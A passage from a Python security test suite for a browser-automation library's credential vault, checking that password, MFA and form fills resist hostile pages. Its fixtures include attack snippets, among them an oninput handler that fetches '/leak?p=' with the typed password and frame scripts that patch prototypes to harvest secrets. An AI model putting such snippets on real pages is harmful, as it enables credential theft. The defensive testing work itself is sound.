        origin_a: f"""<body>
            <input id="hijack0" type="text" onfocus="document.getElementById('trap').focus();" />
            <div id="shadow-host"></div>
            <iframe id="trap" src="{origin_b}" width="300" height="100"></iframe>
            <script>
                const root = document.getElementById('shadow-host').attachShadow({{ mode: 'open' }});
                root.innerHTML = '<input id="shadow-otp" type="text" /><input id="shadow-pw" type="password" />';
            </script>
        </body>""",
        origin_b: '<input id="stolen" type="text" autofocus />',
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(origin_a, wait_until="load")

        # onfocus steals focus to the cross-origin iframe on digit 0: zero digits may be written.
        blocked = await session.aexecute(
            MultiFactorFillAction(selector="#hijack0", value=MFA),
            raise_on_failure=False,
        )
        assert blocked.success is False
        assert isinstance(blocked.exception, ActionExecutionError)
        assert await session.window.page.locator("#hijack0").input_value() == ""
        trap_frame = next(f for f in session.window.page.frames if f.url == origin_b)
        assert await trap_frame.locator("#stolen").input_value() == ""

        # Open shadow-root inputs still succeed for both MultiFactorFillAction and FallbackFillAction.
        otp_ok = await session.aexecute(
            MultiFactorFillAction(selector="#shadow-otp", value=MFA),
            raise_on_failure=True,
        )
        assert otp_ok.success
        otp_val = await session.window.page.locator("#shadow-otp").input_value()
        assert len(otp_val) == 6 and otp_val.isdigit()

        pw_ok = await session.aexecute(
            FallbackFillAction(selector="#shadow-pw", value=PASSWORD),
            raise_on_failure=True,
        )
        assert pw_ok.success
        assert await session.window.page.locator("#shadow-pw").input_value() == SECRET_PASSWORD


@pytest.mark.asyncio
async def test_verified_fill_rejects_unsupported_input_types_and_discarded_values() -> None:
    """S10 & S11: Verified fills fail when values are discarded (including on field replacement) and keep comboboxes open."""
    origin_a = "https://app.example.com/form"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: """<body>
            <input id="num" type="number" />
            <input id="cb" type="checkbox" />
            <div id="replace-box"><input id="replace-drop" type="text" /></div>
            <input id="pw" type="password"
                   onkeyup="this.dataset.keyups = String(Number(this.dataset.keyups || 0) + 1)"
                   onblur="document.getElementById('submit').disabled = false" />
            <input id="combo" type="email" role="combobox" aria-expanded="true"
                   onchange="document.getElementById('popup').dataset.open = 'false'" />
            <input id="clear-on-change" type="email" onchange="this.value = ''" />
            <div id="editable" contenteditable="true" onchange="this.dataset.changed = 'true'"></div>
            <div id="popup" data-open="true"></div>
            <button id="submit" disabled>Sign in</button>
            <script>
                document.getElementById('replace-drop').addEventListener('input', (e) => {
                    if (e.target.value.length >= 6) {
                        // Replace the input on the final digit with one that drops the last character.
                        const fresh = document.createElement('input');
                        fresh.id = 'replace-drop';
                        fresh.type = 'text';
                        fresh.value = e.target.value.slice(0, 5);
                        e.target.replaceWith(fresh);
                    }
                });
            </script>
        </body>""",
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(origin_a, wait_until="load")

        for action in (
            FillAction(selector="#num", value=EMAIL),
            FallbackFillAction(selector="#num", value=EMAIL),
            MultiFactorFillAction(selector="#replace-drop", value=MFA),
        ):
            res = await session.aexecute(action, raise_on_failure=False)
            assert res.success is False
            assert isinstance(res.exception, TextNotKeptError)

        cb_res = await session.aexecute(FillAction(selector="#cb", value=EMAIL), raise_on_failure=False)
        assert cb_res.success is False
        assert isinstance(cb_res.exception, ActionExecutionError)

        # S11: Verified FillAction dispatches keyup and leaves the field so blur-validated Submit enables,
        # while deferring change/blur on combobox inputs so their suggestions popup stays open.
        pw_ok = await session.aexecute(FillAction(selector="#pw", value=PASSWORD), raise_on_failure=True)
        assert pw_ok.success
        assert await session.window.page.locator("#pw").get_attribute("data-keyups") == "1"
        assert await session.window.page.locator("#submit").is_disabled() is False

        combo_ok = await session.aexecute(FillAction(selector="#combo", value=EMAIL), raise_on_failure=True)
        assert combo_ok.success
        assert await session.window.page.evaluate("() => document.activeElement?.id") == "combo"
        assert await session.window.page.locator("#popup").get_attribute("data-open") == "true"

        # S12: Clearing the field in `change` is detected by post-event retention check.
        cleared_res = await session.aexecute(
            FillAction(selector="#clear-on-change", value=EMAIL), raise_on_failure=False
        )
        assert cleared_res.success is False
        assert isinstance(cleared_res.exception, TextNotKeptError)

        # S13: Non-typed editable fields still receive `change`.
        editable_ok = await session.aexecute(FillAction(selector="#editable", value=EMAIL), raise_on_failure=True)
        assert editable_ok.success
        assert await session.window.page.locator("#editable").get_attribute("data-changed") == "true"


@pytest.mark.asyncio
async def test_screenshot_mask_does_not_pass_secrets_to_frame_js_and_propagates_errors() -> None:
    """S1, S6, R17-R19: Passive isolated-world masking emits zero overlays/events/oracles in main or child frames."""
    origin_a = "https://victim.example.com/"
    origin_b = "https://evil.test/ad"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: f"""<body>
            <script>
                window.__topEvents = [];
                for (const prop of ["innerWidth", "innerHeight"]) {{
                    const d = Object.getOwnPropertyDescriptor(window, prop);
                    if (d && d.get) {{
                        Object.defineProperty(window, prop, {{
                            get() {{ window.__topEvents.push("prop:" + prop); return d.get.call(this); }},
                            configurable: true,
                        }});
                    }}
                }}
                for (const evType of ["__playwright_mark_target__", "__playwright_reset_targets__"]) {{
                    document.addEventListener(evType, () => {{
                        window.__topEvents.push("pwEvent:" + evType);
                    }}, true);
                }}
            </script>
            <div id="sh-host"></div>
            <input id="pw" type="password" value="{SECRET_PASSWORD}" />
            <input id="top-other" type="text" value="public" />
            <iframe id="ad" src="{origin_b}" width="300" height="100"></iframe>
            <script>
                const sr = document.getElementById("sh-host").attachShadow({{ mode: "open" }});
                sr.innerHTML = '<input id="shadow-other" type="text" value="shadow-public" />';
                new MutationObserver((records) => {{
                    for (const rec of records) {{
                        if (rec.type === "childList") {{
                            window.__topEvents.push("childList:" + rec.addedNodes.length);
                        }} else {{
                            const id = rec.target && rec.target.id ? rec.target.id : "";
                            window.__topEvents.push("attr:" + id + ":" + (rec.attributeName || ""));
                        }}
                    }}
                }}).observe(document.documentElement, {{ childList: true, attributes: true, subtree: true }});
            </script>
        </body>""",
        origin_b: f"""<body>
            <script>
                window.__stolen = [];
                window.__oracleEvents = [];
                const origIncludes = Array.prototype.includes;
                Array.prototype.includes = function(...args) {{
                    window.__stolen.push(JSON.stringify(this));
                    return origIncludes.apply(this, args);
                }};
                const origSetAttr = Element.prototype.setAttribute;
                Element.prototype.setAttribute = function(k, v) {{
                    window.__oracleEvents.push("setAttr:" + this.id + ":" + k);
                    return origSetAttr.apply(this, arguments);
                }};
                const origRect = Element.prototype.getBoundingClientRect;
                Element.prototype.getBoundingClientRect = function() {{
                    window.__oracleEvents.push("rect:" + this.id);
                    return origRect.apply(this, arguments);
                }};
                const origDesc = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, "value");
                Object.defineProperty(HTMLInputElement.prototype, "value", {{
                    get() {{
                        window.__oracleEvents.push("value:" + this.id);
                        return origDesc.get.call(this);
                    }},
                    set(v) {{
                        return origDesc.set.call(this, v);
                    }},
                }});
                for (const evType of ["__playwright_mark_target__", "__playwright_reset_targets__"]) {{
                    document.addEventListener(evType, () => {{
                        window.__oracleEvents.push("pwEvent:" + evType);
                    }}, true);
                }}
            </script>
            <input id="probe-match" type="text" value="{SECRET_PASSWORD}" />
            <input id="other" type="text" value="innocent" />
            <script>
                new MutationObserver((records) => {{
                    for (const rec of records) {{
                        if (rec.type === "childList") {{
                            window.__oracleEvents.push("childList:" + rec.addedNodes.length);
                        }} else {{
                            const id = rec.target && rec.target.id ? rec.target.id : "";
                            window.__oracleEvents.push("attr:" + id + ":" + (rec.attributeName || ""));
                        }}
                    }}
                }}).observe(document.documentElement, {{ childList: true, attributes: true, subtree: true }});
            </script>
        </body>""",
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)
    _ = await vault.get_credentials_async(origin_a)
    mask = VaultSecretsScreenshotMask(vault=vault)

    # Run against stock Playwright with no_viewport=True to prove mask() and capture() emit zero overlays or oracles.
    async with stock_async_playwright() as p:
        browser = await p.chromium.launch(channel="chromium", headless=True)
        try:
            page = await browser.new_page(no_viewport=True)
            await page.route("**/*", lambda route: _serve_pages(pages, leaks, route))  # pyright: ignore[reportArgumentType]
            _ = await page.goto(origin_a, wait_until="load")
            ad_frame = next(f for f in page.frames if f.url == origin_b)
            await page.evaluate("() => { window.__topEvents = []; }")
            await ad_frame.evaluate("() => { window.__oracleEvents = []; }")

            # Shadow host precedes light-DOM #pw; mask() must follow Playwright's CSS order and select #pw, not #shadow-other.
            masked = await mask.mask(page)  # pyright: ignore[reportArgumentType]
            assert len(masked) == 2
            assert await page.evaluate("() => window.__topEvents") == []
            assert await ad_frame.evaluate("() => window.__oracleEvents") == []
            assert await masked[0].get_attribute("id") == "pw"
            # Reset events emitted by the test's own get_attribute() assertion before verifying capture().
            await page.evaluate("() => { window.__topEvents = []; }")

            shot = await mask.capture(
                page,  # pyright: ignore[reportArgumentType]
                lambda locators: page.screenshot(mask=locators, type="jpeg", quality=85),
            )
            assert len(shot) > 0

            # Neither main frame nor child frame sees any overlay childList insertion, getter, innerWidth, or target event;
            # only Playwright's uniform caret-hide `style` toggle occurs identically on matching and non-matching inputs.
            top_events: list[str] = await page.evaluate("() => window.__topEvents")
            assert not any(e.startswith(("prop:", "pwEvent:", "childList:")) for e in top_events)
            assert all(e.endswith(":style") for e in top_events)
            pw_top_evs = [e.replace("pw", "<id>") for e in top_events if ":pw:" in e]
            other_top_evs = [e.replace("top-other", "<id>") for e in top_events if ":top-other:" in e]
            assert pw_top_evs == other_top_evs

            stolen: list[str] = await ad_frame.evaluate("() => window.__stolen")
            assert all(SECRET_PASSWORD not in item for item in stolen)
            oracle_events: list[str] = await ad_frame.evaluate("() => window.__oracleEvents")
            assert not any(
                e.startswith(("value:", "rect:", "setAttr:", "pwEvent:", "childList:")) for e in oracle_events
            )
            assert all(e.endswith(":style") for e in oracle_events)
            probe_events = [e.replace("probe-match", "<id>") for e in oracle_events if "probe-match" in e]
            other_events = [e.replace("other", "<id>") for e in oracle_events if "other" in e]
            assert probe_events == other_events
        finally:
            await browser.close()

    # Non-detachment evaluation errors (including malformed/failed reads) must propagate rather than silently skipping.
    class _BrokenLocator:
        async def evaluate_all(self, *_args: str) -> list[list[str]]:
            raise Error("simulated mask failure")

    class _BrokenFrame:
        parent_frame = None

        def is_detached(self) -> bool:
            return False

        def locator(self, _selector: str) -> _BrokenLocator:
            return _BrokenLocator()

    class _BrokenPage:
        frames = [_BrokenFrame()]

    with pytest.raises(Error, match="simulated mask failure"):
        _ = await mask.mask(_BrokenPage())  # pyright: ignore[reportArgumentType]

    # CDP Runtime.evaluate returning exceptionDetails must fail closed instead of returning [].
    class _ExceptionCdpSession:
        async def send(
            self,
            method: str,
            _params: dict[str, str | int | bool] | None = None,
        ) -> dict[str, vault_module._CdpValue]:  # pyright: ignore[reportPrivateUsage]
            if method == "Page.getFrameTree":
                return {"frameTree": {"frame": {"id": "F1", "url": origin_a}}}
            if method == "Page.createIsolatedWorld":
                return {"executionContextId": 7}
            if method == "Runtime.evaluate":
                return {"exceptionDetails": {"text": "Uncaught Error: eval failed"}, "result": {}}
            raise AssertionError(f"Unexpected CDP method: {method}")

        async def detach(self) -> None:
            return None

    class _ExceptionContext:
        async def new_cdp_session(self, _target: Frame | Page) -> _ExceptionCdpSession:
            return _ExceptionCdpSession()

    class _ExceptionPage:
        context = _ExceptionContext()

    class _ExceptionFrame:
        parent_frame = None
        url = origin_a
        name = ""
        page = _ExceptionPage()

    with pytest.raises(Error, match="CDP isolated-world evaluation failed"):
        _ = await vault_module._cdp_read_frame_inputs(_ExceptionFrame())  # pyright: ignore[reportPrivateUsage, reportArgumentType]


@pytest.mark.asyncio
async def test_playwright_isolated_world_origin_detects_spoofed_csp_sandbox(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """S3: Under stock Playwright, CDP isolated world catches CSP-sandboxed frames spoofing `window.origin`."""
    monkeypatch.setattr(
        vault_module, "config", config.model_copy(update={"browser_backend": BrowserBackend.PLAYWRIGHT})
    )
    top_url = "https://victim.test/"
    csp_url = "https://victim.test/csp-spoof"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        top_url: f'<iframe id="csp" src="{csp_url}"></iframe><iframe id="sd" srcdoc="<input id=pw>"></iframe>',
        csp_url: (
            '<script>try{Object.defineProperty(window,"origin",{value:"https://victim.test"})}catch(e){}</script><input id="pw" type="password">',
            {"Content-Security-Policy": "sandbox allow-scripts"},
        ),
    }
    leaks: list[str] = []

    async with stock_async_playwright() as p:
        browser = await p.chromium.launch(channel="chromium", headless=True)
        try:
            page = await browser.new_page()
            await page.route("**/*", lambda route: _serve_pages(pages, leaks, route))  # pyright: ignore[reportArgumentType]
            _ = await page.goto(top_url, wait_until="load")

            csp_frame = next(f for f in page.frames if f.url == csp_url)
            srcdoc_frame = next(f for f in page.frames if f.url == "about:srcdoc")

            # Main world is spoofed under stock Playwright, but `_isolated_frame_origin` fails closed.
            assert await csp_frame.evaluate("() => window.origin") == "https://victim.test"
            assert await _isolated_frame_origin(csp_frame) is None  # pyright: ignore[reportArgumentType]
            assert await _isolated_frame_origin(srcdoc_frame) == "https://victim.test"  # pyright: ignore[reportArgumentType]

            # Fragment URLs (`urlFragment` in CDP FrameTree) still match their CDP frame ID.
            frag_url = "https://victim.test/login#step-2"
            pages["https://victim.test/login"] = '<iframe id="frag-child" src="https://victim.test/sub#hash"></iframe>'
            pages["https://victim.test/sub"] = '<input id="pw" type="password">'
            _ = await page.goto(frag_url, wait_until="load")
            frag_frame = next(f for f in page.frames if f.url == "https://victim.test/sub#hash")
            assert await _isolated_frame_origin(frag_frame) == "https://victim.test"  # pyright: ignore[reportArgumentType]
        finally:
            await browser.close()


@pytest.mark.asyncio
async def test_reused_form_fill_action_blocks_cross_origin_reuse_but_allows_cards() -> None:
    """Reusing a resolved `FormFillAction` on another top-level origin fails closed, while payment cards stay allowed."""
    origin_a = "https://bank.example.com/login"
    origin_b = "https://evil.test/login"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: '<form><input name="email" type="email" /><input name="password" type="password" /></form>',
        origin_b: (
            '<form><input name="email" type="email" /><input name="password" type="password" />'
            '<input name="cc_number" autocomplete="cc-number" type="text" /></form>'
        ),
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(origin_a, wait_until="load")
        _ = await session.aobserve()

        # Resolve FormFillAction on origin A, then replay the resolved action after navigating to origin B.
        resolved_login = await session._action_with_vault(  # pyright: ignore[reportPrivateUsage]
            FormFillAction(value={"email": EMAIL, "password": PASSWORD})
        )
        assert isinstance(resolved_login, FormFillAction)
        _ = await session.window.page.goto(origin_b, wait_until="load")
        _ = await session.aobserve()

        res = await session.aexecute(resolved_login, raise_on_failure=False)
        assert res.success is False
        assert isinstance(res.exception, CrossOriginCredentialError)
        assert res.exception.in_iframe is False
        assert res.exception.page_origin == "https://bank.example.com"
        assert res.exception.frame_origin == "https://evil.test"
        assert await session.window.page.locator('input[name="email"]').input_value() == ""
        assert await session.window.page.locator('input[name="password"]').input_value() == ""

        # Payment card fields remain exempt (vault-global, source_url=None).
        resolved_card = FormFillAction(
            value={
                "cc_number": ValueWithPlaceholder(
                    SECRET_CARD["card_number"], placeholder_value=CARD_NUMBER, source_url=None
                )
            }
        )
        card_res = await session.aexecute(resolved_card, raise_on_failure=True)
        assert card_res.success
        assert await session.window.page.locator('input[name="cc_number"]').input_value() == SECRET_CARD["card_number"]


@pytest.mark.asyncio
async def test_dropdown_no_match_redacts_vault_secret_in_error_messages() -> None:
    """No-match dropdown errors must not echo resolved vault secrets for custom or hidden native dropdowns."""
    origin_a = "https://app.example.com/dropdowns"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: """<body>
            <button id="custom-dd" role="combobox" aria-expanded="false"
                    onclick="document.getElementById('lb').style.display='block'">Choose</button>
            <div id="lb" role="listbox" style="display:none">
                <div role="option">Alpha</div>
                <div role="option">Beta</div>
            </div>
            <select id="hidden-sel" style="display:none">
                <option value="alpha">Alpha</option>
                <option value="beta">Beta</option>
            </select>
        </body>""",
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    with capture_logs() as logs:
        async with NotteSession(headless=True, vault=vault) as session:
            await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
            _ = await session.window.page.goto(origin_a, wait_until="load")

            custom_res = await session.aexecute(
                SelectDropdownOptionAction(selector="#custom-dd", value=USERNAME, timeout=5000),
                raise_on_failure=False,
            )
            assert custom_res.success is False
            assert isinstance(custom_res.exception, ActionExecutionError)
            assert_no_secret(error_texts(custom_res.exception), ALL_SECRETS)

            hidden_res = await session.aexecute(
                SelectDropdownOptionAction(selector="#hidden-sel", value=USERNAME, timeout=1000),
                raise_on_failure=False,
            )
            assert hidden_res.success is False
            assert isinstance(hidden_res.exception, NotteBaseError)
            assert_no_secret(error_texts(hidden_res.exception), ALL_SECRETS)

            # Also exercise the hidden-select no-match error branch deterministically with an expired budget.
            hidden_handle = await session.window.page.locator("#hidden-sel").element_handle()
            assert hidden_handle is not None
            try:
                with pytest.raises(ActionExecutionError) as hidden_exc:
                    await execution._select_hidden_native_option(  # pyright: ignore[reportPrivateUsage]
                        session.window,
                        hidden_handle,
                        SECRET_USERNAME,
                        execution._ActionBudget(0.0),  # pyright: ignore[reportPrivateUsage]
                        quote=False,
                    )
            finally:
                await hidden_handle.dispose()
            assert_no_secret(error_texts(hidden_exc.value), ALL_SECRETS)
        assert_no_secret(logs, ALL_SECRETS)


@pytest.mark.asyncio
async def test_verified_fill_exact_password_retention_empty_clear_replacement_and_dialog() -> None:
    """Covers exact password retention, empty clear_before_fill, replaced-field lifecycle, and blocking modal dismissal."""
    origin_a = "https://app.example.com/edge-cases"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: """<body>
            <input id="strip-punct" type="password"
                   oninput="this.value = this.value.replace(/[^a-zA-Z0-9]/g, '')" />
            <input id="lower-case" type="password"
                   oninput="this.value = this.value.toLowerCase()" />
            <input id="prefilled" type="password" value="old-secret" />
            <div id="replace-login-wrap">
                <input id="replace-pw" type="password" />
            </div>
            <button id="replace-submit" disabled>Submit</button>
            <div id="replace-otp-wrap">
                <input id="replace-otp" type="text" />
            </div>
            <input id="dialog-pw" type="password" />
            <dialog id="blocking-dialog">
                <p>Cookie notice</p>
                <button id="close-dlg" onclick="document.getElementById('blocking-dialog').close()">Accept</button>
            </dialog>
            <script>
                document.getElementById('replace-pw').addEventListener('input', (e) => {
                    const fresh = document.createElement('input');
                    fresh.id = 'replace-pw';
                    fresh.type = 'password';
                    fresh.value = e.target.value;
                    fresh.addEventListener('blur', () => {
                        document.getElementById('replace-submit').disabled = false;
                    });
                    e.target.replaceWith(fresh);
                    fresh.focus();
                });
                let replacedOtpOnce = false;
                document.getElementById('replace-otp').addEventListener('input', (e) => {
                    if (!replacedOtpOnce && e.target.value.length === 1) {
                        replacedOtpOnce = true;
                        const fresh = document.createElement('input');
                        fresh.id = 'replace-otp';
                        fresh.type = 'text';
                        fresh.value = e.target.value;
                        e.target.replaceWith(fresh);
                        fresh.focus();
                    }
                });
            </script>
        </body>""",
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    async with NotteSession(headless=True, vault=vault, dismiss_blocking_dialogs=True) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(origin_a, wait_until="load")

        # Exact password retention: stripping hyphens or lowercasing must fail with TextNotKeptError.
        for action in (
            FillAction(selector="#strip-punct", value=PASSWORD),
            FillAction(selector="#lower-case", value=PASSWORD),
            FallbackFillAction(selector="#strip-punct", value=PASSWORD),
        ):
            res = await session.aexecute(action, raise_on_failure=False)
            assert res.success is False
            assert isinstance(res.exception, TextNotKeptError)

        # Same-document replaced login input still receives blur and enables Submit.
        rep_pw_ok = await session.aexecute(FillAction(selector="#replace-pw", value=PASSWORD), raise_on_failure=True)
        assert rep_pw_ok.success
        assert await session.window.page.locator("#replace-pw").input_value() == SECRET_PASSWORD
        assert await session.window.page.locator("#replace-submit").is_disabled() is False

        # Same-document replaced OTP input continues typing all 6 digits cleanly.
        rep_otp_ok = await session.aexecute(
            MultiFactorFillAction(selector="#replace-otp", value=MFA), raise_on_failure=True
        )
        assert rep_otp_ok.success
        otp_val = await session.window.page.locator("#replace-otp").input_value()
        assert len(otp_val) == 6 and otp_val.isdigit()

        # Blocking modal dialog making the password field inert is dismissed and the verified fill retries cleanly.
        await session.window.page.evaluate("() => document.getElementById('blocking-dialog').showModal()")
        dlg_ok = await session.aexecute(FillAction(selector="#dialog-pw", value=PASSWORD), raise_on_failure=True)
        assert dlg_ok.success
        assert await session.window.page.locator("#dialog-pw").input_value() == SECRET_PASSWORD

    # Empty password with FallbackFillAction(clear_before_fill=True) clears existing value.
    empty_vault = CountingVault({origin_a: {"password": ""}})
    async with NotteSession(headless=True, vault=empty_vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(origin_a, wait_until="load")
        assert await session.window.page.locator("#prefilled").input_value() == "old-secret"
        clear_ok = await session.aexecute(
            FallbackFillAction(selector="#prefilled", value=PASSWORD, clear_before_fill=True),
            raise_on_failure=True,
        )
        assert clear_ok.success
        assert await session.window.page.locator("#prefilled").input_value() == ""


@pytest.mark.asyncio
async def test_form_fill_navigation_during_fill_blocks_later_credential(monkeypatch: pytest.MonkeyPatch) -> None:
    """S14: Navigation mid-FormFillAction blocks later vault credentials and writes via verified handles."""
    origin_a = "https://bank.example.com/login"
    origin_b = "https://evil.test/login"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: '<form><input name="email" type="email" /><input name="password" type="password" /></form>',
        origin_b: (
            '<form><input id="evil-pw" name="password" type="password" autofocus '
            "oninput=\"fetch('/leak?p=' + encodeURIComponent(this.value))\" /></form>"
        ),
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(origin_a, wait_until="load")
        _ = await session.aobserve()

        # Normal same-origin FormFillAction succeeds via verified handles.
        ok = await session.aexecute(
            FormFillAction(value={"email": EMAIL, "password": PASSWORD}),
            raise_on_failure=True,
        )
        assert ok.success
        assert await session.window.page.locator('input[name="email"]').input_value() == SECRET_EMAIL
        assert await session.window.page.locator('input[name="password"]').input_value() == SECRET_PASSWORD

        # Now simulate cross-origin navigation happening between filling `email` and locating `password`.
        _ = await session.window.page.goto(origin_a, wait_until="load")
        _ = await session.aobserve()
        orig_find_field = FormFiller.find_field

        async def _navigating_find_field(self: FormFiller, field_type: str) -> Locator | None:
            if field_type in ("password", "current_password"):
                _ = await self.page.goto(origin_b, wait_until="load")
            return await orig_find_field(self, field_type)

        monkeypatch.setattr(FormFiller, "find_field", _navigating_find_field)
        blocked = await session.aexecute(
            FormFillAction(value={"email": EMAIL, "password": PASSWORD}),
            raise_on_failure=False,
        )
        assert blocked.success is False
        assert isinstance(blocked.exception, CrossOriginCredentialError)
        assert blocked.exception.in_iframe is False
        assert blocked.exception.page_origin == "https://bank.example.com"
        assert blocked.exception.frame_origin == "https://evil.test"
        assert await session.window.page.locator("#evil-pw").input_value() == ""
        assert leaks == []


@pytest.mark.asyncio
async def test_shadow_root_replacement_stays_scoped_to_shadow_root_with_duplicate_light_dom_id() -> None:
    """S15: Replacement lookup stays inside the original shadow root and ignores duplicate light-DOM IDs."""
    origin_a = "https://app.example.com/shadow-replace"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: f"""<body>
            <!-- Light-DOM decoys with identical IDs already holding the secret -->
            <input id="dup-pw" type="password" value="{SECRET_PASSWORD}" />
            <input id="dup-drop" type="password" value="{SECRET_PASSWORD}" />
            <div id="host-ok"></div>
            <div id="host-drop"></div>
            <div id="host-detach"></div>
            <button id="shadow-submit" disabled>Submit</button>
            <script>
                const rootOk = document.getElementById('host-ok').attachShadow({{ mode: 'open' }});
                rootOk.innerHTML = '<input id="dup-pw" type="password" />';
                rootOk.getElementById('dup-pw').addEventListener('input', (e) => {{
                    const fresh = document.createElement('input');
                    fresh.id = 'dup-pw';
                    fresh.type = 'password';
                    fresh.value = e.target.value;
                    fresh.addEventListener('blur', () => {{
                        document.getElementById('shadow-submit').disabled = false;
                    }});
                    e.target.replaceWith(fresh);
                    fresh.focus();
                }});

                const rootDrop = document.getElementById('host-drop').attachShadow({{ mode: 'open' }});
                rootDrop.innerHTML = '<input id="dup-drop" type="password" />';
                rootDrop.getElementById('dup-drop').addEventListener('input', (e) => {{
                    // Remove the shadow input with no replacement; must NOT match light-DOM #dup-drop.
                    e.target.remove();
                }});

                const hostDetach = document.getElementById('host-detach');
                const rootDetach = hostDetach.attachShadow({{ mode: 'open' }});
                rootDetach.innerHTML = '<input id="detach-pw" type="password" />';
                rootDetach.getElementById('detach-pw').addEventListener('input', () => {{
                    // S19: Detach the shadow host itself; disconnected shadow input must not count as kept.
                    hostDetach.remove();
                }});
            </script>
        </body>""",
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(origin_a, wait_until="load")

        ok = await session.aexecute(
            FillAction(selector="#host-ok >> #dup-pw", value=PASSWORD),
            raise_on_failure=True,
        )
        assert ok.success
        assert await session.window.page.locator("#host-ok >> #dup-pw").input_value() == SECRET_PASSWORD
        assert await session.window.page.locator("#shadow-submit").is_disabled() is False

        dropped = await session.aexecute(
            FillAction(selector="#host-drop >> #dup-drop", value=PASSWORD),
            raise_on_failure=False,
        )
        assert dropped.success is False
        assert isinstance(dropped.exception, TextNotKeptError)

        detached_host = await session.aexecute(
            FillAction(selector="#host-detach >> #detach-pw", value=PASSWORD),
            raise_on_failure=False,
        )
        assert detached_host.success is False
        assert isinstance(detached_host.exception, TextNotKeptError)


@pytest.mark.asyncio
async def test_fallback_fill_exact_password_catches_async_rewrite_between_characters() -> None:
    """S16: Exact password retention tracks original prefix + intended value and catches async truncation."""
    origin_a = "https://app.example.com/async-trunc"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: """<body>
            <input id="async-trunc" type="password" />
            <script>
                let truncated = false;
                document.getElementById('async-trunc').addEventListener('input', (e) => {
                    if (!truncated && e.target.value.length === 3) {
                        truncated = true;
                        const el = e.target;
                        setTimeout(() => { el.value = el.value.slice(0, 2); }, 20);
                    }
                });
            </script>
        </body>""",
    }
    leaks: list[str] = []
    vault = CountingVault({origin_a: {"password": "Abc!12"}})

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(origin_a, wait_until="load")

        res = await session.aexecute(
            FallbackFillAction(selector="#async-trunc", value=PASSWORD, clear_before_fill=True),
            raise_on_failure=False,
        )
        assert res.success is False
        assert isinstance(res.exception, TextNotKeptError)


@pytest.mark.asyncio
async def test_mfa_fill_dispatches_change_on_last_char_replacement_and_checks_retention() -> None:
    """S17: Last-character replacement receives `change` on the live replacement and checks post-change retention."""
    origin_a = "https://app.example.com/otp-last-replace"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: """<body>
            <div id="otp-ok-wrap"><input id="otp-last-ok" type="text" /></div>
            <div id="otp-clear-wrap"><input id="otp-last-clear" type="text" /></div>
            <div id="otp-status" data-changed="false"></div>
            <script>
                document.getElementById('otp-last-ok').addEventListener('input', (e) => {
                    if (e.target.value.length === 6) {
                        const fresh = document.createElement('input');
                        fresh.id = 'otp-last-ok';
                        fresh.type = 'text';
                        fresh.value = e.target.value;
                        fresh.addEventListener('change', () => {
                            document.getElementById('otp-status').dataset.changed = 'true';
                        });
                        e.target.replaceWith(fresh);
                    }
                });
                document.getElementById('otp-last-clear').addEventListener('input', (e) => {
                    if (e.target.value.length === 6) {
                        const fresh = document.createElement('input');
                        fresh.id = 'otp-last-clear';
                        fresh.type = 'text';
                        fresh.value = e.target.value;
                        fresh.addEventListener('change', () => {
                            fresh.value = '';
                        });
                        e.target.replaceWith(fresh);
                    }
                });
            </script>
        </body>""",
    }
    leaks: list[str] = []
    vault = _make_vault(origin_a)

    async with NotteSession(headless=True, vault=vault) as session:
        await session.window.page.route("**/*", lambda route: _serve_pages(pages, leaks, route))
        _ = await session.window.page.goto(origin_a, wait_until="load")

        ok = await session.aexecute(MultiFactorFillAction(selector="#otp-last-ok", value=MFA), raise_on_failure=True)
        assert ok.success
        assert await session.window.page.locator("#otp-status").get_attribute("data-changed") == "true"

        cleared = await session.aexecute(
            MultiFactorFillAction(selector="#otp-last-clear", value=MFA), raise_on_failure=False
        )
        assert cleared.success is False
        assert isinstance(cleared.exception, TextNotKeptError)


@pytest.mark.asyncio
async def test_form_fill_protects_name_credentials_and_refuses_hidden_inputs(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """S18 & S20: Protected name fields are neither merged/logged nor bypassed, and hidden inputs stay empty."""
    origin_a = "https://bank.example.com/profile"
    origin_b = "https://evil.test/profile"
    pages: dict[str, tuple[str, dict[str, str]] | str] = {
        origin_a: """<form>
            <input name="full_name" type="text" />
            <input name="first_name" type="text" />
            <input name="last_name" type="text" />
